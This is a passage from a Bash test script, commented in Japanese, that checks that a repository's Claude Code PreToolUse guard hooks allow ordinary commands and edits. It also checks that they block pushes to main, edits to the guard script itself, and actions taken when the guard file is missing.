  [ $? -eq 2 ] && echo DENY || echo ALLOW
}
ts() {
  _mine || return 0
  local exp="$1" label="$2"; shift 2
  local got; got="$(run_settings_hook "$@")"
  if [ "$got" = "$exp" ]; then PASS=$((PASS+1));
  else FAIL=$((FAIL+1)); _ng '  NG  期待=%-5s 実際=%-5s  [.claude/settings.json] %s\n' "$exp" "$got" "$label"; fi
}
_HOOKS="$(python3 -c '
import json,sys
try:
    d = json.load(open(sys.argv[1], encoding="utf-8"))
except Exception:
    sys.exit(0)
for e in ((d.get("hooks") or {}).get("PreToolUse") or []):
    for h in (e.get("hooks") or []):
        c = str(h.get("command") or "")
        if "guard-main.sh" in c:
            print(str(e.get("matcher") or "") + "\t" + c)' "$_ROOT/.claude/settings.json")"
_NB=0; _NE=0
always_begin                                  # 呼び手の Repository の設定を照らすので、 一部だけ流すときも流す
while IFS=$'\t' read -r _mt _cmd; do
  [ -n "$_cmd" ] || continue
  case "$_mt" in
    Bash)
      _NB=$((_NB+1))
      ts ALLOW "Bash: ふつうの命令"            "$_cmd" "$_ROOT" Bash "ls"
      ts DENY  "Bash: main への push"          "$_cmd" "$_ROOT" Bash "git push origin main"
      ts DENY  "Bash: ガードのファイルが無い"   "$_cmd" "$WORK/no_guard" Bash "ls" ;;
    *Edit*)
      _NE=$((_NE+1))
      ts ALLOW "$_mt: ふつうのファイル"         "$_cmd" "$_ROOT" Edit "src/a.py"
      ts DENY  "$_mt: ガードの書き換え"         "$_cmd" "$_ROOT" Edit ".claude/hooks/guard-main.sh"
      ts DENY  "$_mt: ガードのファイルが無い"   "$_cmd" "$WORK/no_guard" Edit "src/a.py" ;;
  esac
done <<< "$_HOOKS"
# Bash と Edit のガードのフックが、 それぞれ 1 つずつある
tcheck ".claude/settings.json のガードのフックの数（Bash $_NB・Edit $_NE。どちらも 1 のはず。ファイルが無いときも 0）" \
  test "$_NB" = 1 -a "$_NE" = 1
always_end

# 文書の件数とは照らさない（MirumeAI/.github#406）。 前は CI_ROOT の CLAUDE.md の「<数> ケース」と実測を
# 照らしていたので、 ここにケースを 1 つ足すたびに、 再利用 workflow を呼ぶ全部の Repository の検査が、
# 件数の行を直す写しの同期の Pull Request が merge するまで落ちていた。 件数は文書に書かず、 ここの出力を見る。

_finish
